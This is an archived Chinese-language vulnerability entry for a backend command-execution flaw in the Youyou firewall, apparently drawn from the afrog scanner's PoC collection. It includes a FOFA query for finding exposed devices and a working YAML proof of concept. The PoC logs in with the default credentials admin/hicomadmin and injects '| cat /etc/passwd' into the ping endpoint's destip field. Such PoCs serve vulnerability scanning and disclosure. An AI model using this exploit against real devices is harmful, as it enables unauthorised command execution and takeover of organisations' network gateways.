---
title: 'youyou-firewall-rce: 佑友防火墙 后台命令执行漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: youyou firewall
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/youyou-firewall-rce.yaml
biupoc_url: https://poc.biu.life/ti/CqLUdOiF0IsgIDCh7atPHwA06H5n56h0i_KIb4mr2mQWUAEhPhqjerpYNZN1NhbGSZPpyiXnLD7MSzUDnKSHHl49qdkLDJDlJ84zw-UWqzId0qgDrUoroQ
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%BD%91%E5%8F%8B%E9%98%B2%E7%81%AB%E5%A2%99/%E4%BD%91%E5%8F%8B%E9%98%B2%E7%81%AB%E5%A2%99%E5%90%8E%E5%8F%B0%E6%8E%A5%E5%8F%A3maintain%E5%AD%98%E5%9C%A8%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/loser-time/p/14685734.html
- https://www.ctfiot.com/78730.html
- https://www.saury.net/1520.html
- https://cn-sec.com/archives/343001.html
- https://github.com/tzwlhack/Vulnerability/blob/main/%E4%BD%91%E5%8F%8B%E9%98%B2%E7%81%AB%E5%A2%99%20%E5%90%8E%E5%8F%B0RCE-%E9%BB%98%E8%AE%A4%E5%8F%A3%E4%BB%A4.md
- https://peiqi.wgpsec.org/wiki/iot/%E4%BD%91%E5%8F%8B/%E4%BD%91%E5%8F%8B%E9%98%B2%E7%81%AB%E5%A2%99%20%E5%90%8E%E5%8F%B0%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.html
- https://www.cnvd.org.cn/flaw/show/CNVD-2021-12687
---

# youyou-firewall-rce: 佑友防火墙 后台命令执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/CqLUdOiF0IsgIDCh7atPHwA06H5n56h0i_KIb4mr2mQWUAEhPhqjerpYNZN1NhbGSZPpyiXnLD7MSzUDnKSHHl49qdkLDJDlJ84zw-UWqzId0qgDrUoroQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：youyou firewall
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

佑友防火墙+路由，保障您的网络更安全更稳定。弥补传统路由器因内外人数增加带来的网络延迟和不稳定问题；防火墙模块具备了防黑功能，防止ARP等病毒骚扰；佑友防火墙网关同时还配备了上网行为管理模块，可以合理有效控制员工上网行为，大大降低了员工上网中病毒的概率，同时高效使用公司带宽，不会造成网络阻塞等状况。佑友防火墙系统存在远程命令执行漏洞，攻击者通过漏洞可以获取服务器权限，导致服务器失陷。fofa-query: title="佑友防火墙"

## PoC

```yaml
id: youyou-firewall-rce

info:
  name: 佑友防火墙 后台命令执行漏洞
  author: daffainfo
  severity: critical
  verified: true
  description: |
    佑友防火墙+路由，保障您的网络更安全更稳定。弥补传统路由器因内外人数增加带来的网络延迟和不稳定问题；防火墙模块具备了防黑功能，防止ARP等病毒骚扰；佑友防火墙网关同时还配备了上网行为管理模块，可以合理有效控制员工上网行为，大大降低了员工上网中病毒的概率，同时高效使用公司带宽，不会造成网络阻塞等状况。佑友防火墙系统存在远程命令执行漏洞，攻击者通过漏洞可以获取服务器权限，导致服务器失陷。
    fofa-query: title="佑友防火墙"
  reference:
    - https://mp.weixin.qq.com/s/DE34Gu6Dw9hBbkdJqizSYQ
    
set:
  hosturl: request.url
rules:
    r0:
        request:
            method: POST
            path: /index.php?c=user&a=ajax_save
            body: username=admin&password=hicomadmin&language=zh-cn
        expression: |
            response.status == 200 && response.body.bcontains(b'"success":true') && response.body.bcontains(b'"message":') && response.raw_header.bcontains(b'Set-Cookie')  && response.raw_header.bcontains(b'FWSESSID=')
        output:
            search: '"Set-Cookie: FWSESSID=(?P<phpsession>.*?)\n".bsubmatch(response.raw_header)'
            phpsession: search["phpsession"]
    r1:
        request:
            method: POST
            path: /index.php?c=maintain&a=ping
            headers:
                Cookie: "FWSESSID={{phpsession}};   lange=zh-cn"
            body: interface=&destip=127.0.0.1+%7C+cat+/etc/passwd
        expression: response.status == 200 &&  "root:.*?:[0-9]*:[0-9]*:".bmatches(response.body)
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_youyou-firewall-rce-佑友防火墙-后台命令执行漏洞.yaml`](../../pocs/2025/2025_youyou-firewall-rce-佑友防火墙-后台命令执行漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/youyou-firewall-rce.yaml
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%BD%91%E5%8F%8B%E9%98%B2%E7%81%AB%E5%A2%99/%E4%BD%91%E5%8F%8B%E9%98%B2%E7%81%AB%E5%A2%99%E5%90%8E%E5%8F%B0%E6%8E%A5%E5%8F%A3maintain%E5%AD%98%E5%9C%A8%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/loser-time/p/14685734.html
- https://www.ctfiot.com/78730.html
- https://www.saury.net/1520.html
- https://cn-sec.com/archives/343001.html
- https://github.com/tzwlhack/Vulnerability/blob/main/%E4%BD%91%E5%8F%8B%E9%98%B2%E7%81%AB%E5%A2%99%20%E5%90%8E%E5%8F%B0RCE-%E9%BB%98%E8%AE%A4%E5%8F%A3%E4%BB%A4.md
- https://peiqi.wgpsec.org/wiki/iot/%E4%BD%91%E5%8F%8B/%E4%BD%91%E5%8F%8B%E9%98%B2%E7%81%AB%E5%A2%99%20%E5%90%8E%E5%8F%B0%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.html
- https://www.cnvd.org.cn/flaw/show/CNVD-2021-12687
